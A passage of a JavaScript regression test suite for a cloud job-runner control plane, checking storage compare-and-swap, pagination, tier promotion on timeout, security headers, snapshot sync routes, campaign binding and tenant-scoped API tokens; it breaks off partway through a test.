describe("Round-2 Control Plane & Storage regressions (R2-BE-* & R2-CLI-*)", () => {
  const VALID_REPRO_PATCH = [
    "diff --git a/tests/repro_bug.rs b/tests/repro_bug.rs",
    "new file mode 100644",
    "--- /dev/null",
    "+++ b/tests/repro_bug.rs",
    "@@ -0,0 +1,4 @@",
    "+#[test]",
    "+fn repro_bug() {",
    "+    assert_eq!(1 + 1, 3);",
    "+}",
  ].join("\n");
  const VALID_FIX_PATCH = [
    "diff --git a/src/lib.rs b/src/lib.rs",
    "--- a/src/lib.rs",
    "+++ b/src/lib.rs",
    "@@ -1,3 +1,3 @@",
    " pub fn add(a: i32, b: i32) -> i32 {",
    "-    a + b + 1",
    "+    a + b",
    " }",
  ].join("\n");

  function makeStorageTables() {
    const tables = {
      artifacts: new MemoryKeystoneTable(),
      jobs: new MemoryKeystoneTable(),
      device_tokens: new MemoryKeystoneTable(),
      snapshots: new MemoryKeystoneTable(),
      config: new MemoryKeystoneTable(),
      campaigns: new MemoryKeystoneTable(),
      findings: new MemoryKeystoneTable(),
    };
    const storage = new SpockStorage({
      artifacts: tables.artifacts,
      jobs: tables.jobs,
      tokens: tables.device_tokens,
      snapshots: tables.snapshots,
      config: tables.config,
      campaigns: tables.campaigns,
      findings: tables.findings,
    });
    return { tables, storage };
  }

  function makeFakeR2() {
    const store = new Map();
    return {
      store,
      async get(key) {
        const hit = store.get(key);
        if (!hit) return null;
        return {
          size: hit.bytes.byteLength,
          customMetadata: hit.opts?.customMetadata,
          body: new ReadableStream({
            start(ctrl) {
              ctrl.enqueue(hit.bytes);
              ctrl.close();
            },
          }),
          async arrayBuffer() {
            return hit.bytes.buffer.slice(hit.bytes.byteOffset, hit.bytes.byteOffset + hit.bytes.byteLength);
          },
          async text() {
            return new TextDecoder().decode(hit.bytes);
          },
        };
      },
      async put(key, value, opts) {
        let bytes;
        if (typeof value === "string") {
          bytes = new TextEncoder().encode(value);
        } else if (value instanceof Uint8Array) {
          bytes = new Uint8Array(value);
        } else if (value instanceof ArrayBuffer) {
          bytes = new Uint8Array(value);
        } else if (value && typeof value.getReader === "function") {
          const reader = value.getReader();
          const chunks = [];
          let total = 0;
          while (true) {
            const { done, value: chunk } = await reader.read();
            if (done) break;
            if (chunk) {
              chunks.push(chunk);
              total += chunk.byteLength;
            }
          }
          bytes = new Uint8Array(total);
          let off = 0;
          for (const c of chunks) {
            bytes.set(c, off);
            off += c.byteLength;
          }
        } else {
          bytes = new Uint8Array(0);
        }
        store.set(key, { bytes, opts });
        return { size: bytes.byteLength };
      },
      async delete(key) {
        store.delete(key);
      },
    };
  }

  async function withWorkerModule(fn) {
    const mod = await import("node:module");
    const hooks = mod.registerHooks({
      resolve(specifier, context, nextResolve) {
        if (specifier === "cloudflare:workers") {
          return {
            shortCircuit: true,
            url: "data:text/javascript,export class DurableObject { constructor(ctx, env) { this.ctx = ctx; this.env = env; } } export class WorkerEntrypoint {} export class RpcTarget {}",
          };
        }
        if (specifier === "keystonedb/server") {
          return {
            shortCircuit: true,
            url: `data:text/javascript,${encodeURIComponent(
              `export class Keystone {}
               export class KeystoneOutboxDrainerDO {}
               export class KeystoneRouterDO {}
               export class KeystoneShardDO {}
               export class KeystoneTable {
                 constructor(env, table) {
                   this._inner = env && env.__tables && env.__tables[String(table)];
                   if (!this._inner) throw new Error("missing mock KeystoneTable for " + String(table));
                 }
                 get(k) { return this._inner.get(k); }
                 put(k, v, o) { return this._inner.put(k, v, o); }
                 rm(k, o) { return this._inner.rm(k, o); }
                 scan(t, o) { return this._inner.scan(t, o); }
                 stats() { return this._inner.stats(); }
               }`,
            )}`,
          };
        }
        if (specifier === "keystonedb/client") {
          return {
            shortCircuit: true,
            url: `data:text/javascript,${encodeURIComponent(
              `export class KeystoneReadCache {
                 constructor(table) { this._table = table; }
                 get(k) { return this._table.get(k); }
                 put(k, v, o) { return this._table.put(k, v, o); }
                 rm(k, o) { return this._table.rm(k, o); }
               }`,
            )}`,
          };
        }
        return nextResolve(specifier, context);
      },
    });
    try {
      const workerMod = await import(`../src/index.ts?r2test=${Date.now()}_${Math.random()}`);
      return await fn(workerMod);
    } finally {
      hooks.deregister();
    }
  }

  const fakeExecCtx = {
    waitUntil() {},
    passThroughOnException() {},
  };

  it("R2-BE-01: isCasWriteSucceeded checks swapped first, fails closed, and MemoryKeystoneTable.put returns { swapped, value, previous }", async () => {
    assert.equal(isCasWriteSucceeded({ swapped: true }), true);
    assert.equal(isCasWriteSucceeded({ swapped: false }), false);
    assert.equal(isCasWriteSucceeded({ swapped: false, written: true, ok: true }), false);
    assert.equal(isCasWriteSucceeded({ written: true }), true);
    assert.equal(isCasWriteSucceeded({ written: false }), false);
    assert.equal(isCasWriteSucceeded({ ok: true }), true);
    assert.equal(isCasWriteSucceeded({ ok: false }), false);
    // Fail closed when none of swapped/written/ok is present
    assert.equal(isCasWriteSucceeded({}), false);
    assert.equal(isCasWriteSucceeded(null), false);
    assert.equal(isCasWriteSucceeded(undefined), false);
    assert.equal(isCasWriteSucceeded("ok"), false);

    const table = new MemoryKeystoneTable();
    const r1 = await table.put(["k", "1"], { v: 1 }, { ifAbsent: true });
    assert.deepEqual(r1, { swapped: true, value: { v: 1 }, previous: undefined });
    assert.equal("written" in r1, false);

    const r2 = await table.put(["k", "1"], { v: 2 }, { ifAbsent: true });
    assert.deepEqual(r2, { swapped: false, value: { v: 1 }, previous: { v: 1 } });

    const r3 = await table.put(["k", "1"], { v: 3 }, { expected: { v: 999 } });
    assert.deepEqual(r3, { swapped: false, value: { v: 1 }, previous: { v: 1 } });

    const r4 = await table.put(["k", "1"], { v: 3 }, { expected: { v: 1 } });
    assert.deepEqual(r4, { swapped: true, value: { v: 3 }, previous: { v: 1 } });

    // End-to-end CAS via SpockStorage
    const { storage } = makeStorageTables();
    const c1 = await storage.claimFindingDedupKey("dk-r2", "f-1");
    const c2 = await storage.claimFindingDedupKey("dk-r2", "f-2");
    assert.equal(c1.claimed, true);
    assert.equal(c2.claimed, false);
    assert.equal(c2.existingId, "f-1");
  });

  it("R2-BE-02: KeystoneTable.scan uses first-arg continuation cursor (ignoring options.cursor) across scanAllEntries, getJobLogs & scanFindingsPrefix", async () => {
    const table = new MemoryKeystoneTable();
    for (let i = 1; i <= 5; i++) {
      await table.put(["item", String(i).padStart(4, "0")], { i });
    }
    const p1 = await table.scan(["item"], { limit: 2, direction: "asc" });
    assert.equal(p1.entries.length, 2);
    assert.equal(typeof p1.cursor, "string");

    // Passing cursor in options MUST be ignored (mirrors real KeystoneDB!)
    const badPage = await table.scan(["item"], { limit: 2, direction: "asc", cursor: p1.cursor });
    assert.deepEqual(
      badPage.entries.map((e) => e.value),
      [{ i: 1 }, { i: 2 }],
      "options.cursor must be ignored so buggy callers fail pagination",
    );

    // Passing cursor as arg 1 advances to page 2 & 3
    const p2 = await table.scan(p1.cursor, { limit: 2, direction: "asc" });
    assert.deepEqual(
      p2.entries.map((e) => e.value),
      [{ i: 3 }, { i: 4 }],
    );
    const p3 = await table.scan(p2.cursor, { limit: 2, direction: "asc" });
    assert.deepEqual(
      p3.entries.map((e) => e.value),
      [{ i: 5 }],
    );
    assert.equal(p3.cursor, null);

    // Verify getJobLogs, scanFindingsPrefix, and scanAllEntries paginate across multiple pages
    const { storage } = makeStorageTables();
    await storage.createJob({
      id: "job-pag",
      kind: "test",
      spec: "a.spock",
      user: "alice",
      shardsRequested: 1,
    });
    for (let i = 0; i < 650; i++) {
      await storage.appendLog("job-pag", "info", "r1", `line-${i}`);
    }
    const logsAfter600 = await storage.getJobLogs("job-pag", 600, 100);
    // createJob writes seq 1 ("queued"), so 650 appendLog calls yield seq 2..651 -> 51 entries > 600.
    assert.equal(logsAfter600.length, 51);
    assert.equal(logsAfter600[0].seq, 601);
    assert.equal(logsAfter600[50].seq, 651);

    for (let i = 0; i < 230; i++) {
      await storage.createFinding(
        {
          id: `f-pag-${i}`,
          repo: "org/repo",
          baseSha: "a".repeat(40),
          bugSlug: `bug-${i}`,
          title: `Bug ${i}`,
          severity: "high",
          ecosystem: "rust",
          visibility: "private",
          status: i < 210 ? "pending_verify" : "verified",
          dedupKey: `dk-${i}`,
          reproCmd: "cargo test",
          reproFiles: ["tests/a.rs"],
          fixFiles: ["src/a.rs"],
          r2Prefix: `findings/f-pag-${i}`,
          hasBundle: false,
          user: "alice",
          createdAt: 1000 + i,
          updatedAt: 1000 + i,
        },
        { force: true },
      );
    }
    const verifiedFindings = await storage.listFindings({ status: "verified", limit: 50 });
    assert.equal(verifiedFindings.length, 20);

    // scanAllEntries via listUserTokens (>500 rows)
    const tokNow = Date.now();
    for (let i = 0; i < 520; i++) {
      await storage.saveDeviceToken(`hash-${i}`, {
        id: `tok-${String(i).padStart(4, "0")}`,
        user: "alice",
        githubUserId: 77,
        deviceName: "cli",
        createdAt: tokNow + i,
      });
    }
    const allTokens = await storage.listUserTokens("gh:77");
    assert.equal(allTokens.length, 520);
  });

  it("R2-BE-13: Tier-1 per-shard timeout promotes cleanly to Tier-2 instead of HTTP 502 aborted", async () => {
    const { storage } = makeStorageTables();
    const alarmData = new Map();
    const coordinator = new JobCoordinatorCore({
      storage,
      publish() {},
      alarmStorage: {
        async get(k) { return alarmData.get(k); },
        async put(k, v) { alarmData.set(k, v); },
        async delete(k) { alarmData.delete(k); },
        async setAlarm() {},
        async deleteAlarm() {},
      },
      dispatchTier1Shard: async (_tier1, _body, _shard, signal) => {
        // Mirror runDstShardInTier1Dynamic: wait for abort, then return { ok: false, promotable: false, reason: "aborted" }
        await new Promise((resolve) => {
          if (signal.aborted) return resolve();
          signal.addEventListener("abort", () => resolve(), { once: true });
        });
        assert.equal(signal.reason, "tier1_timeout");
        return { ok: false, promotable: false, reason: "aborted" };
      },
      dispatchShard: async (_runnerName, req) =>
        new Response(
          JSON.stringify({
            runner_id: "tier2-r0",
            seed_start: req.seed_start,
            seed_end: req.seed_end,
            elapsed_ms: 5,
            result: {
              test: req.test_name,
              runtime: "wasm",
              expected: "ok",
              actual: "ok",
              passed: true,
              seeds_run: req.seed_end - req.seed_start,
              failed_seed: null,
              coverage: { missing_actions: [], missing_fields: [] },
            },
          }),
          { status: 200, headers: { "content-type": "application/json" } },
        ),
    });

    await storage.createJob({
      id: "job-t1-timeout",
      kind: "test",
      spec: "spec.spock",
      testName: "t",
      user: "alice",
      shardsRequested: 1,
      executionTier: "tier1-dynamic",
    });

    const out = await coordinator.run({
      jobId: "job-t1-timeout",
      body: {
        files: [{ path: "spec.spock", hash: "a".repeat(64) }],
        spec: "spec.spock",
        test_name: "t",
        seed_start: 0,
        seed_end: 5,
      },
      shards: [{ index: 0, seed_start: 0, seed_end: 5 }],
      effectiveInstanceType: "standard-1",
      poolTag: "pool",
      cwasmSnapId: null,
      shardTimeoutMs: 40,
      stopOnFail: false,
      started: Date.now(),
      tier1: {
        wasmHash: "b".repeat(64),
        specHash: "a".repeat(64),
        specPath: "spec.spock",
        testConfig: { testName: "t", runtime: "wasm", steps: 10, seedStart: 0, seedEnd: 5 },
      },
    });

    assert.equal(out.status, 200, "Tier-1 timeout must promote to Tier-2 and succeed, not 502");
    assert.equal(out.payload.execution_tier, "tier2-promoted");
    assert.match(String(out.payload.promotion_reason), /timed out/);
    const job = await storage.getJob("job-t1-timeout");
    assert.equal(job?.status, "passed");
    assert.equal(job?.executionTier, "tier2-promoted");
  });

  it("R2-BE-03, R2-BE-06, R2-BE-08, R2-BE-11, R2-BE-15: immutable headers, Tier-1 snapshotId, separate cwasm sync, PrShepherd single core, bounded Response read", async () => {
    await withWorkerModule(async (mod) => {
      // [R2-BE-03] securityHeadersMiddleware on immutable-headers Response & 101 skip
      const { Hono } = await import("hono");
      const testApp = new Hono();
      testApp.use("*", mod.securityHeadersMiddleware);
      testApp.get("/immutable", () => {
        const res = new Response("asset-body", {
          status: 200,
          headers: { "x-asset": "ok", "x-frame-options": "ALLOWALL" },
        });
        const frozenHeaders = new Proxy(res.headers, {
          get(target, prop) {
            if (prop === "set" || prop === "append" || prop === "delete") {
              return () => {
                throw new TypeError("Can't modify immutable headers");
              };
            }
            const val = Reflect.get(target, prop, target);
            return typeof val === "function" ? val.bind(target) : val;
          },
        });
        Object.defineProperty(res, "headers", { value: frozenHeaders });
        return res;
      });
      const immRes = await testApp.fetch(new Request("https://spock.cloud/immutable"));
      assert.equal(immRes.status, 200);
      assert.equal(await immRes.text(), "asset-body");
      assert.equal(immRes.headers.get("x-asset"), "ok");
      assert.equal(immRes.headers.get("x-frame-options"), "DENY");
      assert.equal(immRes.headers.get("content-security-policy"), "frame-ancestors 'none'");
      assert.equal(immRes.headers.get("x-content-type-options"), "nosniff");
      assert.equal(immRes.headers.get("referrer-policy"), "strict-origin-when-cross-origin");

      // 101 skip check
      let wsTouched = false;
      const wsCtx = {
        res: {
          status: 101,
          headers: {
            set() {
              wsTouched = true;
            },
          },
        },
      };
      await mod.securityHeadersMiddleware(wsCtx, async () => {});
      assert.equal(wsTouched, false);

      // [R2-BE-15] readBoundedBytes accepts Response & enforces maxBytes on streaming body without content-length
      const smallResp = new Response(
        new ReadableStream({
          start(ctrl) {
            ctrl.enqueue(new Uint8Array([1, 2, 3]));
            ctrl.enqueue(new Uint8Array([4, 5]));
            ctrl.close();
          },
        }),
      );
      const smallBytes = await mod.readBoundedBytes(smallResp, 10);
      assert.deepEqual(Array.from(smallBytes), [1, 2, 3, 4, 5]);

      let cancelled = false;
      const hugeResp = new Response(
        new ReadableStream({
          start(ctrl) {
            ctrl.enqueue(new Uint8Array(64));
            ctrl.enqueue(new Uint8Array(64));
          },
          cancel() {
            cancelled = true;
          },
        }),
      );
      await assert.rejects(
        () => mod.readBoundedBytes(hugeResp, 100),
        (err) => err?.status === 413 && /exceeds max size/.test(err.message),
      );
      assert.equal(cancelled, true);

      // [R2-BE-11] PrShepherd initializes core ONCE in constructor (no makeCore())
      const { tables } = makeStorageTables();
      const shepherdStore = new Map();
      const shepherdCtx = {
        waitUntil() {},
        storage: {
          async get(k) { return shepherdStore.get(k); },
          async put(k, v) { shepherdStore.set(k, v); },
          async setAlarm() {},
          async deleteAlarm() {},
        },
      };
      const shepherd = new mod.PrShepherd(shepherdCtx, { __tables: tables });
      assert.equal(typeof shepherd.makeCore, "undefined");
      const coreRef1 = shepherd.core;
      assert.ok(coreRef1, "PrShepherd.core must be initialized in constructor");
      const stRes = await shepherd.fetch(new Request("http://shepherd/state"));
      assert.equal(stRes.status, 200);
      assert.strictEqual(shepherd.core, coreRef1);

      // [R2-BE-08] SpockRunner syncs wasi-state via /internal/snapshots/* and cwasm via /internal/cwasm/*
      const { tables: runnerTables, storage: runnerStorage } = makeStorageTables();
      const fakeR2 = makeFakeR2();
      await fakeR2.put("snapshots/wasi-snap-1", new Uint8Array([1, 2, 3]));
      await fakeR2.put("snapshots/cwasm-snap-1", new Uint8Array([9, 8, 7, 6]));
      await runnerStorage.saveSnapshotMeta({
        id: "wasi-snap-1",
        kind: "wasi-state",
        wasmHash: "a".repeat(64),
        r2Key: "snapshots/wasi-snap-1",
        size: 3,
        user: "alice",
        createdAt: Date.now(),
      });
      await runnerStorage.saveSnapshotMeta({
        id: "cwasm-snap-1",
        kind: "cwasm",
        wasmHash: "a".repeat(64),
        r2Key: "snapshots/cwasm-snap-1",
        size: 4,
        user: "alice",
        createdAt: Date.now(),
      });
      const containerCalls = [];
      const fakePort = {
        async fetch(url, init) {
          const u = new URL(String(url));
          const method = init?.method ?? "GET";
          containerCalls.push({ method, pathname: u.pathname });
          if (u.pathname === "/health") return new Response("ok", { status: 200 });
          if (u.pathname === "/internal/artifacts/check") {
            return Response.json({ present: ["a".repeat(64)], missing: [] });
          }
          if (u.pathname === "/internal/snapshots/check") {
            const b = JSON.parse(String(init?.body ?? "{}"));
            return Response.json({ present: [], missing: b.ids });
          }
          if (u.pathname === "/internal/cwasm/check") {
            const b = JSON.parse(String(init?.body ?? "{}"));
            return Response.json({ missing: b.ids });
          }
          if (u.pathname.startsWith("/internal/snapshots/") && method === "PUT") {
            return Response.json({ ok: true });
          }
          if (u.pathname.startsWith("/internal/cwasm/") && method === "PUT") {
            return Response.json({ ok: true });
          }
          if (u.pathname === "/internal/test") {
            return Response.json({ ok: true });
          }
          return new Response("not found", { status: 404 });
        },
      };
      const runnerCtx = {
        id: { toString: () => "runner-test-1" },
        waitUntil() {},
        blockConcurrencyWhile(fn) { return fn(); },
        container: {
          running: true,
          images: { runner: {} },
          setInactivityTimeout: async () => {},
          monitor: () => new Promise(() => {}),
          getTcpPort: () => fakePort,
        },
      };
      const runner = new mod.SpockRunner(runnerCtx, { __tables: runnerTables, SNAPSHOTS: fakeR2 });
      const testRes = await runner.fetch(
        new Request("http://runner/internal/test", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            files: [{ path: "app.wasm", hash: "a".repeat(64) }],
            spec: "spec.spock",
            test_name: "t",
            seed_start: 0,
            seed_end: 1,
            snapshot_id: "wasi-snap-1",
            cwasm_snapshot_id: "cwasm-snap-1",
          }),
        }),
      );
      assert.equal(testRes.status, 200);
      assert.ok(
        containerCalls.some((c) => c.method === "POST" && c.pathname === "/internal/snapshots/check"),
        "wasi-state checked via /internal/snapshots/check",
      );
      assert.ok(
        containerCalls.some((c) => c.method === "PUT" && c.pathname === "/internal/snapshots/wasi-snap-1"),
        "wasi-state pushed via PUT /internal/snapshots/:id",
      );
      assert.ok(
        containerCalls.some((c) => c.method === "POST" && c.pathname === "/internal/cwasm/check"),
        "cwasm checked via /internal/cwasm/check",
      );
      assert.ok(
        containerCalls.some((c) => c.method === "PUT" && c.pathname === "/internal/cwasm/cwasm-snap-1"),
        "cwasm pushed via PUT /internal/cwasm/:id",
      );
      assert.equal(
        containerCalls.some((c) => c.pathname === "/internal/snapshots/cwasm-snap-1"),
        false,
        "cwasm must NEVER be pushed to /internal/snapshots/*",
      );

      // Refuses pushing a wasi-state snapshot via cwasm_snapshot_id
      const badCwasmRes = await runner.fetch(
        new Request("http://runner/internal/test", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            files: [{ path: "app.wasm", hash: "a".repeat(64) }],
            spec: "spec.spock",
            test_name: "t",
            seed_start: 0,
            seed_end: 1,
            cwasm_snapshot_id: "wasi-snap-1",
          }),
        }),
      );
      assert.equal(badCwasmRes.status, 500);
      assert.match(await badCwasmRes.text(), /non-cwasm/);

      // [R2-BE-06] POST /v1/test with snapshot_id passes { snapshotId } to classifyTestTier1 -> skips Tier-1
      const { tables: t1Tables, storage: t1Storage } = makeStorageTables();
      const specSrc = `test t {\n  runtime = "wasm"\n  sut = "app.wasm"\n  seeds = 0..5\n}\n`;
      const specBytes = new TextEncoder().encode(specSrc);
      const specHash = await sha256Hex(specBytes);
      // Minimal valid core Wasm header
      const wasmBytes = new Uint8Array([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]);
      const wasmHash = await sha256Hex(wasmBytes);
      await t1Storage.putArtifact(specHash, "spock", "spec.spock", specBytes);
      await t1Storage.putArtifact(wasmHash, "wasm", "app.wasm", wasmBytes);
      await t1Storage.saveSnapshotMeta({
        id: "snap-t1-skip",
        kind: "wasi-state",
        wasmHash,
        r2Key: "snapshots/snap-t1-skip",
        size: 10,
        user: "local-dev",
        createdAt: Date.now(),
      });
      let coordStartPayload = null;
      const t1Env = {
        __tables: t1Tables,
        LOADER: { get() { throw new Error("should not invoke LOADER"); } },
        ASSETS: { async fetch() { return new Response("", { status: 404 }); } },
        JOB_COORDINATOR: {
          getByName() {
            return {
              async fetch(_url, init) {
                coordStartPayload = JSON.parse(String(init?.body ?? "{}"));
                return Response.json({ ok: true });
              },
            };
          },
        },
      };
      const t1Res = await mod.app.fetch(
        new Request("http://127.0.0.1/v1/test", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            files: [
              { path: "spec.spock", hash: specHash },
              { path: "app.wasm", hash: wasmHash },
            ],
            spec: "spec.spock",
            test_name: "t",
            seed_start: 0,
            seed_end: 5,
            snapshot_id: "snap-t1-skip",
          }),
        }),
        t1Env,
        fakeExecCtx,
      );
      assert.equal(t1Res.status, 200);
      assert.equal(coordStartPayload.tier1, undefined, "snapshot_id must skip Tier-1");
      assert.match(String(coordStartPayload.tier1SkipReason), /snapshot_id requires Tier-2/);
    });
  });

  it("R2-BE-09, R2-BE-10, R2-BE-12, R2-CLI-07: campaign_id repo binding, portal campaign control, vetting authToken, local-node rev_parse_head", async () => {
    await withWorkerModule(async (mod) => {
      const { tables, storage } = makeStorageTables();
      const fakeR2 = makeFakeR2();
      const env = { __tables: tables, SNAPSHOTS: fakeR2 };

      // Seed two campaigns for different repos
      await storage.createCampaign({
        id: "camp-a",
        repo: "org/repo-a",
        baseSha: "a".repeat(40),
        visibility: "private",
        budgetUsd: 5,
        durationMs: 60_000,
        user: "alice",
      });
      await storage.updateCampaign("camp-a", { status: "completed", spentUsd: 1 });
      await storage.createCampaign({
        id: "camp-b",
        repo: "org/repo-b",
        baseSha: "b".repeat(40),
        visibility: "private",
        budgetUsd: 5,
        durationMs: 60_000,
        user: "alice",
      });
      await storage.updateCampaign("camp-b", { status: "paused", spentUsd: 0.5 });

      const baseFindingInput = {
        repo: "org/repo-a",
        base_sha: "a".repeat(40),
        bug_slug: "bug-one",
        title: "Bug one",
        repro_patch: VALID_REPRO_PATCH,
        fix_patch: VALID_FIX_PATCH,
        repro_cmd: "cargo test --test repro_bug",
      };

      // [R2-BE-09] submitFindingService rejects missing campaign_id (404) & mismatched repo (400)
      await assert.rejects(
        () =>
          mod.submitFindingService(env, storage, { authMode: "local-dev", user: "alice" }, () => {}, {
            ...baseFindingInput,
            campaign_id: "camp-missing",
          }),
        (err) => err?.status === 404,
      );
      await assert.rejects(
        () =>
          mod.submitFindingService(env, storage, { authMode: "local-dev", user: "alice" }, () => {}, {
            ...baseFindingInput,
            campaign_id: "camp-b",
          }),
        (err) => err?.status === 400,
      );
      const okSubmit = await mod.submitFindingService(
        env,
        storage,
        { authMode: "local-dev", user: "alice" },
        () => {},
        { ...baseFindingInput, campaign_id: "camp-a" },
      );
      assert.equal(okSubmit.finding.campaignId, "camp-a");

      // [R2-BE-10] portalApi POST /api/campaigns/:id/:action delegates to controlCampaignService
      // Seed portal session for alice maintaining org/repo-a & org/repo-b
      const sid = "sess-portal-r2-long-token";
      const sidHash = await sha256Hex(new TextEncoder().encode(sid));
      await storage.putPortalSession(sidHash, {
        id: "s-1",
        githubUserId: 101,
        login: "alice",
        name: "Alice",
        maintainedRepos: [
          { repo: "org/repo-a", role: "admin", installationId: 1, private: false },
          { repo: "org/repo-b", role: "admin", installationId: 1, private: false },
        ],
        createdAt: Date.now(),
        expiresAt: Date.now() + 3600_000,
      });
      const portalEnv = {
        __tables: tables,
        CAMPAIGN_AGENT: {
          getByName(id) {
            return {
              async fetch(url) {
                const action = new URL(String(url)).pathname.slice(1);
                if (id === "camp-a") {
                  // Terminal campaign stays "completed" even when resume is requested
                  return Response.json({ state: { status: "completed", spentUsd: 1 } });
                }
                if (id === "camp-b" && action === "resume") {
                  return Response.json({ state: { status: "running", spentUsd: 0.5 } });
                }
                return new Response("not found", { status: 404 });
              },
            };
          },
        },
      };
      const reviveRes = await mod.publicApp.fetch(
        new Request("https://spock.cloud/api/campaigns/camp-a/resume", {
          method: "POST",
          headers: {
            cookie: `spock_gh_session=${sid}`,
            origin: "https://spock.cloud",
          },
        }),
        portalEnv,
        fakeExecCtx,
      );
      assert.equal(reviveRes.status, 200);
      assert.equal((await storage.getCampaign("camp-a"))?.status, "completed", "terminal campaign must NOT be revived");

      const resumeRes = await mod.publicApp.fetch(
        new Request("https://spock.cloud/api/campaigns/camp-b/resume", {
          method: "POST",
          headers: {
            cookie: `spock_gh_session=${sid}`,
            origin: "https://spock.cloud",
          },
        }),
        portalEnv,
        fakeExecCtx,
      );
      assert.equal(resumeRes.status, 200);
      assert.equal(
        (await storage.getCampaign("camp-b"))?.status,
        "running",
        "resume must write DO authoritative 'running', never 'active'",
      );

      // [R2-BE-12] stagePublicGithubRepo & handleVetRepo pass githubToken to vetPublicGithubRepo
      const origFetch = globalThis.fetch;
      const seenAuthHeaders = [];
      globalThis.fetch = async (url, init) => {
        const u = String(url);
        const auth = new Headers(init?.headers).get("authorization");
        if (u.startsWith("https://api.github.com/repos/")) {
          seenAuthHeaders.push({ url: u, auth });
          if (u.includes("/tarball/")) {
            return new Response(new Uint8Array([0x1f, 0x8b, 0x08, 0x00]), { status: 200 });
          }
          if (u.includes("/contents/")) {
            return new Response("not found", { status: 404 });
          }
          if (u.includes("/contents")) {
            return Response.json([]);
          }
          if (u.includes("/git/trees/")) {
            return Response.json({ tree: [] });
          }
          return Response.json({
            stargazers_count: 50,
            forks_count: 10,
            archived: false,
            fork: false,
            default_branch: "main",
          });
        }
        return origFetch(url, init);
      };
      try {
        await mod.stagePublicGithubRepo(env, storage, "org/repo-a", "a".repeat(40), {
          githubToken: "ghs_vet_token_123",
        });
        const repoMetaCalls = seenAuthHeaders.filter((c) => !c.url.includes("/tarball/"));
        assert.ok(repoMetaCalls.length >= 2, "expected vetting GitHub API calls");
        assert.ok(
          repoMetaCalls.every((c) => c.auth === "Bearer ghs_vet_token_123"),
          "stagePublicGithubRepo must pass authToken to vetPublicGithubRepo",
        );

        // handleVetRepo also forwards resolved token (GITHUB_FALLBACK_TOKEN)
        seenAuthHeaders.length = 0;
        const vetRes = await mod.app.fetch(
          new Request("http://127.0.0.1/v1/repos/vet", {
            method: "POST",
            headers: { "content-type": "application/json" },
            body: JSON.stringify({ repo: "org/repo-a", base_sha: "a".repeat(40) }),
          }),
          { __tables: tables, GITHUB_FALLBACK_TOKEN: "ghp_fallback_vet_456" },
          fakeExecCtx,
        );
        assert.equal(vetRes.status, 200);
        assert.ok(
          seenAuthHeaders.length >= 2 &&
            seenAuthHeaders.every((c) => c.auth === "Bearer ghp_fallback_vet_456"),
          "handleVetRepo must pass resolved githubToken to vetPublicGithubRepo",
        );

        // [R2-CLI-07] triggerRepoScanService local-node fallback uses action: "rev_parse_head" (NOT run_cmd)
        globalThis.fetch = async (url) => {
          if (String(url).includes("/commits/")) {
            return new Response(JSON.stringify({ message: "Not Found" }), { status: 404 });
          }
          return new Response("", { status: 404 });
        };
        let capturedNodeRpc = null;
        const scanEnv = {
          __tables: tables,
          NODE_HUB: {
            getByName() {
              return {
                async fetch(_url, init) {
                  capturedNodeRpc = JSON.parse(String(init?.body ?? "{}"));
                  return Response.json({
                    ok: true,
                    data: { ok: true, sha: "deadbeef".repeat(5), stdout: "deadbeef".repeat(5) + "\n" },
                  });
                },
              };
            },
          },
          CAMPAIGN_AGENT: {
            getByName() {
              return {
                async fetch() {
                  return Response.json({ state: { status: "running", spentUsd: 0 } });
                },
              };
            },
          },
        };
        const scanOut = await mod.triggerRepoScanService(scanEnv, storage, () => {}, {
          repo: "org/private-local",
          isPrivate: true,
          user: "alice",
          nodeOwnerKey: "gh:101",
          nodeId: "node-local-1",
          tier: "pro",
        });
        assert.equal(scanOut.status, 201);
        assert.equal(capturedNodeRpc.method, "explore");
        assert.equal(capturedNodeRpc.params.action, "rev_parse_head");
        assert.equal(capturedNodeRpc.params.repo, "org/private-local");
        assert.equal(capturedNodeRpc.params.cmd, undefined, "must NOT send run_cmd/git rev-parse");
      } finally {
        globalThis.fetch = origFetch;
      }
    });
  });

  it("R2-CLI-01..05: publicApp & operator /v1/nodes, /v1/jobs, /v1/findings?status, strip verify_now/force, tenant-scoped snapshots", async () => {
    await withWorkerModule(async (mod) => {
      const { tables, storage } = makeStorageTables();
      const fakeR2 = makeFakeR2();

      // Mint two non-admin tenant tokens + one operator token
      const tokA = "spock_tenant_a_token";
      const tokB = "spock_tenant_b_token";
      const tokOp = "spock_operator_token";
      await storage.saveDeviceToken(await sha256Hex(new TextEncoder().encode(tokA)), {
        id: "t-a",
        user: "tenant-a",
        githubUserId: 1001,
        scope: "user",
        allowedRepos: ["org/repo-a"],
        deviceName: "cli-a",
        createdAt: Date.now(),
      });
      await storage.saveDeviceToken(await sha256Hex(new TextEncoder().encode(tokB)), {
        id: "t-b",
        user: "tenant-b",
        githubUserId: 1002,
        scope: "user",
        allowedRepos: ["org/repo-b"],
        deviceName: "cli-b",
        createdAt: Date.now(),
      });
      await storage.saveDeviceToken(await sha256Hex(new TextEncoder().encode(tokOp)), {
        id: "t-op",
        user: "operator-1",
        scope: "operator",
        deviceName: "cli-op",
        createdAt: Date.now(),
      });

      let verifierCalled = false;
      const nodeHubOwnersQueried = [];
      const env = {
        __tables: tables,
        SPOCK_PUBLIC_PORTAL: "1",
        SNAPSHOTS: fakeR2,
        NODE_HUB: {
          getByName(ownerKey) {
            nodeHubOwnersQueried.push(ownerKey);
            return {
              async fetch() {
                return Response.json({
                  nodes: [{ id: `node-for-${ownerKey}`, ownerKey, status: "online" }],
                });
              },
            };
          },
        },
        VERIFIER_SANDBOX: {
          getByName() {
            verifierCalled = true;
            return { async fetch() { return Response.json({ ok: true }); } };
          },
        },
      };

      // [R2-CLI-01] GET /v1/nodes on publicApp (non-admin) and on operator app
      const nodesARes = await mod.publicApp.fetch(
        new Request("https://spock.cloud/v1/nodes", {
          headers: { authorization: `Bearer ${tokA}` },
        }),
        env,
        fakeExecCtx,
      );
      assert.equal(nodesARes.status, 200);
      const nodesAJson = await nodesARes.json();
      assert.equal(nodesAJson.nodes[0].ownerKey, "gh:1001");

      const nodesOpRes = await mod.app.fetch(
        new Request("https://spock.cloud/v1/nodes", {
          headers: { authorization: `Bearer ${tokOp}` },
        }),
        env,
        fakeExecCtx,
      );
      assert.equal(nodesOpRes.status, 200);
      const nodesOpJson = await nodesOpRes.json();
